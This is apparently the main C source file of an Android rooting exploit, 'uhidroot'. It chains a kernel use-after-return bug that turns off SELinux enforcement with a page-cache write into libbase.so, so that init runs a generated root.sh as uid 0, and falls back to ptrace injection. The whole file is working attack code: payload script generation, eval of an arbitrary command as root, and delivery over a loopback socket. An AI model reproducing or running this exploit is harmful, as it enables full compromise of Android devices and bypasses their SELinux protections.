/*
 * uhidroot native payload: CVE-2026-143204 (RebirthRoot UAR) +
 * CVE-2026-145930 (Dirty Wrap) temporary root.
 *
 * Combined chain:
 *   1. UAR Stage A/B (uar_stage.c, adapted from xplicit-dev/RebirthRoot):
 *      TCP request-child UAR → KASLR/cred leak → fake skb destructor chain
 *      clears selinux_state.enforcing and grants effective capabilities.
 *   2. Dirty Wrap (dirtywrap.c): kTLS page-cache write patches
 *      /system/lib64/libbase.so GetProperty; init runs root.sh as uid 0.
 *      If that fails, fall back to RebirthRoot's ptrace injection.
 *   3. root.sh runs the configured handover command (late-load.sh).
 *
 * Every kernel offset/symbol comes from the flat JSON profile (--profile).
 */
#define _GNU_SOURCE
#include "profile.h"
#include "uar_params.h"

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <time.h>
#include <unistd.h>

struct uar_profile g_profile;

/* Implemented by uar_race.c / uar_stage.c. */
int uar_stage_run(void);
int dw_try_root(void);

static FILE *g_log_file;
static char g_log_path[256];
static char g_workdir[192];

static void mkdir_p(const char *path)
{
    char tmp[256];
    size_t n = strlen(path);
    if (n >= sizeof(tmp)) return;
    memcpy(tmp, path, n + 1);
    for (size_t i = 1; i < n; i++) {
        if (tmp[i] == '/') {
            tmp[i] = 0;
            (void)mkdir(tmp, 0777);
            tmp[i] = '/';
        }
    }
    (void)mkdir(tmp, 0777);
}

void tool_log_flat(const char *line)
{
    if (!g_log_file) return;
    fprintf(g_log_file, "%s\n", line);
    fflush(g_log_file);
}

static void tlog(const char *fmt, ...)
{
    char buf[2048];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fprintf(stderr, "%s\n", buf);
    fflush(stderr);
    if (g_log_file) {
        fprintf(g_log_file, "%s\n", buf);
        fflush(g_log_file);
    }
}

static void sh_quote(const char *in, char *out, size_t outlen)
{
    size_t o = 0;
    if (outlen < 3) { if (outlen) out[0] = 0; return; }
    out[o++] = '\'';
    for (const char *p = in; *p && o + 5 < outlen; p++) {
        if (*p == '\'') {
            memcpy(out + o, "'\\''", 4);
            o += 4;
        } else {
            out[o++] = *p;
        }
    }
    out[o++] = '\'';
    out[o] = 0;
}

static int write_root_script(void)
{
    const char *cmd = getenv("UHIDROOT_SHELL_CMD");
    if (!cmd || !*cmd) cmd = "id; getenforce";
    char script[256], out[256], rc[256], done[256], done_tmp[256], cmdq[1024];
    snprintf(script, sizeof(script), "%s/root.sh", g_workdir);
    snprintf(out, sizeof(out), "%s/root.out", g_workdir);
    snprintf(rc, sizeof(rc), "%s/root.rc", g_workdir);
    snprintf(done, sizeof(done), "%s/ROOT_DONE", g_workdir);
    snprintf(done_tmp, sizeof(done_tmp), "%s/ROOT_DONE.tmp", g_workdir);
    sh_quote(cmd, cmdq, sizeof(cmdq));

    char body[4096];
    int n = snprintf(body, sizeof(body),
        "#!/system/bin/sh\n"
        "PATH=/system/bin:/vendor/bin:/system/xbin:/sbin; export PATH\n"
        "umask 0\n"
        "OUT=%s\n"
        ": > \"$OUT\"; chmod 666 \"$OUT\" 2>/dev/null\n"
        "echo \"ctx=$(cat /proc/self/attr/current 2>/dev/null) id=$(id 2>&1 | head -1)\" > \"$OUT\"\n"
        "eval %s\n"
        "RC=$?\n"
        "echo \"[root] rc=$RC\" >> \"$OUT\"\n"
        "echo \"$RC\" > %s; chmod 666 %s 2>/dev/null\n"
        "chmod 666 \"$OUT\" 2>/dev/null\n"
        "echo done > %s; chmod 666 %s 2>/dev/null\n"
        "rm -f %s 2>/dev/null\n"
        "echo done > %s.tmp; chmod 666 %s.tmp 2>/dev/null; mv %s.tmp %s\n",
        out, cmdq, rc, rc, done, done, done, done, done, done, done);
    if (n <= 0 || n >= (int)sizeof(body)) return -1;

    int fd = open(script, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0) return -1;
    ssize_t w = write(fd, body, (size_t)n);
    close(fd);
    (void)chmod(script, 0755);
    return w == n ? 0 : -1;
}

static void dump_root_output(void)
{
    char path[256];
    snprintf(path, sizeof(path), "%s/root.out", g_workdir);
    FILE *f = fopen(path, "r");
    if (!f) return;
    char line[1024];
    while (fgets(line, sizeof(line), f))
        tlog("%s", line);
    fclose(f);
}

/* Talk to RebirthRoot's root_payload (127.0.0.1:<root_port>) and run root.sh. */
static int run_root_shell_command(void)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = htons((uint16_t)g_profile.root_port);
    int ok = 0;
    for (int i = 0; i < 30; i++) {
        if (connect(fd, (struct sockaddr *)&a, sizeof(a)) == 0) { ok = 1; break; }
        usleep(100000);
    }
    if (!ok) { close(fd); return -1; }

    char script[256], wire[512];
    snprintf(script, sizeof(script), "%s/root.sh", g_workdir);
    snprintf(wire, sizeof(wire), "/system/bin/sh %s\nexit\n", script);
    (void)write(fd, wire, strlen(wire));

    char done[256];
    snprintf(done, sizeof(done), "%s/ROOT_DONE", g_workdir);
    int waited = 0;
    char drain[1024];
    while (waited < 120000) {
        while (recv(fd, drain, sizeof(drain), MSG_DONTWAIT) > 0) {}
        if (access(done, R_OK) == 0) {
            close(fd);
            return 0;
        }
        usleep(100000);
        waited += 100;
    }
    close(fd);
    return -1;
}

int uar_deliver_root(void)
{
    const char *m = getenv("UHIDROOT_ROOT_METHOD");
    if (!m || !*m) m = g_profile.root_method;
    int try_dw = !strcmp(m, "combined") || !strcmp(m, "dirtywrap");
    int try_pt = !strcmp(m, "combined") || !strcmp(m, "ptrace");

    if (try_dw) {
        tlog("[*] root delivery: trying CVE-2026-145930 Dirty Wrap (libbase hook)");
        if (dw_try_root() == 0) {
            dump_root_output();
            tlog("[+] pwn success method=dirtywrap");
            return 0;
        }
        tlog("[!] dirtywrap delivery failed");
    }
    if (try_pt) {
        tlog("[*] root delivery: trying RebirthRoot ptrace injection");
        if (pwn_root_via_ptrace() == 0) {
            if (run_root_shell_command() == 0) {
                dump_root_output();
                tlog("[+] pwn success method=ptrace");
                return 0;
            }
            tlog("[-] ptrace root shell did not finish handover");
        } else {
            tlog("[-] ptrace injection failed");
        }
    }
    return -1;
}

static void usage(const char *argv0)
{
    fprintf(stderr,
        "usage: %s [--mode=combined|dirtywrap] [--root-method=combined|dirtywrap|ptrace]\n"
        "          [--profile PATH] [--workdir PATH] [--spray N]\n"
        "          [--spread N MS] [--cpu N] [--force-fire]\n"
        "Env: UHIDROOT_PROFILE, UHIDROOT_WORKDIR, UHIDROOT_SHELL_CMD,\n"
        "     UHIDROOT_ROOT_METHOD, UHIDROOT_ROOT_PAYLOAD, UHIDROOT_MARKER_PATH\n",
        argv0);
}

int main(int argc, char **argv)
{
    const char *profile_path = getenv(UHIDROOT_PROFILE_ENV);
    const char *workdir = getenv(UHIDROOT_WORKDIR_ENV);
    const char *mode = "combined";
    const char *root_method = NULL;
    int cpu = -1;
    unsigned spray = 0, spread = 0, window = 0;
    char err[256] = {0};

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--help") || !strcmp(argv[i], "-h")) {
            usage(argv[0]);
            return 0;
        } else if (!strcmp(argv[i], "--profile") && i + 1 < argc) {
            profile_path = argv[++i];
        } else if (!strcmp(argv[i], "--workdir") && i + 1 < argc) {
            workdir = argv[++i];
        } else if (!strcmp(argv[i], "--mode") && i + 1 < argc) {
            mode = argv[++i];
        } else if (!strncmp(argv[i], "--mode=", 7)) {
            mode = argv[i] + 7;
        } else if (!strcmp(argv[i], "--root-method") && i + 1 < argc) {
            root_method = argv[++i];
        } else if (!strncmp(argv[i], "--root-method=", 14)) {
            root_method = argv[i] + 14;
        } else if (!strcmp(argv[i], "--spray") && i + 1 < argc) {
            spray = (unsigned)strtoul(argv[++i], NULL, 0);
        } else if (!strcmp(argv[i], "--spread") && i + 2 < argc) {
            spread = (unsigned)strtoul(argv[++i], NULL, 0);
            window = (unsigned)strtoul(argv[++i], NULL, 0);
        } else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) {
            cpu = (int)strtol(argv[++i], NULL, 0);
        } else if (!strcmp(argv[i], "--force-fire")) {
            /* accepted for backward-compatible command lines */
        } else {
            fprintf(stderr, "[-] unknown argument: %s\n", argv[i]);
            usage(argv[0]);
            return 1;
        }
    }
    if (!profile_path || !*profile_path) profile_path = UHIDROOT_PROFILE_DEFAULT;
    if (!workdir || !*workdir) workdir = UHIDROOT_WORKDIR;
    if (strlen(workdir) >= sizeof(g_workdir)) {
        fprintf(stderr, "[-] workdir too long\n");
        return 1;
    }
    snprintf(g_workdir, sizeof(g_workdir), "%s", workdir);
    mkdir_p(g_workdir);

    snprintf(g_log_path, sizeof(g_log_path), "%s/tool.log", g_workdir);
    g_log_file = fopen(g_log_path, "a");
    time_t now = time(NULL);
    struct tm tm;
    localtime_r(&now, &tm);
    char ts[64];
    strftime(ts, sizeof(ts), "%Y-%m-%d %H:%M:%S", &tm);
    if (g_log_file) {
        fprintf(g_log_file, "run ts=%s mode=%s\n", ts, mode);
        fflush(g_log_file);
    }

    if (uar_profile_load(profile_path, &g_profile, err, sizeof(err)) != 0) {
        tlog("[-] invalid profile: %s", err);
        if (g_log_file) fclose(g_log_file);
        return 2;
    }
    if (strlen(g_workdir)) {
        snprintf(g_profile.ksu_workdir, sizeof(g_profile.ksu_workdir), "%s", g_workdir);
    }
    if (root_method && *root_method) {
        snprintf(g_profile.root_method, sizeof(g_profile.root_method), "%s", root_method);
    }
    if (spray) (void)spray;
    if (spread || window) (void)spread, (void)window;
    if (cpu >= 0) {
        cpu_set_t set;
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        if (sched_setaffinity(0, sizeof(set), &set) != 0)
            tlog("[w] sched_setaffinity(%d) failed: %s", cpu, strerror(errno));
        else
            tlog("[*] execution core: cpu%d", cpu);
    }

    if (!uar_profile_release_matches(&g_profile)) {
        struct utsname u;
        if (uname(&u) == 0)
            tlog("[-] release mismatch: profile=%s running=%s", g_profile.release, u.release);
        else
            tlog("[-] release mismatch: profile=%s", g_profile.release);
        if (g_log_file) fclose(g_log_file);
        return 2;
    }
    if (strcmp(mode, "combined") != 0 && strcmp(mode, "dirtywrap") != 0) {
        tlog("[-] unsupported mode: %s", mode);
        if (g_log_file) fclose(g_log_file);
        return 1;
    }
    if (strcmp(g_profile.root_method, "combined") != 0 &&
        strcmp(g_profile.root_method, "dirtywrap") != 0 &&
        strcmp(g_profile.root_method, "ptrace") != 0) {
        tlog("[-] unsupported root method: %s", g_profile.root_method);
        if (g_log_file) fclose(g_log_file);
        return 1;
    }

    const char *runmeta = getenv("UHIDROOT_RUNMETA");
    if (runmeta && *runmeta) tlog("[*] %s", runmeta);
    tlog("[*] profile=%s release=%s root_method=%s", profile_path,
         g_profile.release, g_profile.root_method);
    tlog("[*] chain: CVE-2026-143204 UAR + CVE-2026-145930 Dirty Wrap");

    if (write_root_script() != 0) {
        tlog("[-] cannot write root.sh under %s", g_workdir);
        if (g_log_file) fclose(g_log_file);
        return 1;
    }
    char done[256];
    snprintf(done, sizeof(done), "%s/ROOT_DONE", g_workdir);
    unlink(done);

    if (!strcmp(mode, "dirtywrap")) {
        if (dw_try_root() == 0) {
            dump_root_output();
            tlog("[+] pwn success method=dirtywrap");
            if (g_log_file) fclose(g_log_file);
            return 0;
        }
        tlog("[-] dirtywrap ended without root");
        if (g_log_file) fclose(g_log_file);
        return 3;
    }

    int rc = uar_stage_run();
    if (rc != 0) {
        tlog("[-] UAR stage exited rc=%d", rc);
    }
    if (g_log_file) fclose(g_log_file);
    return rc;
}
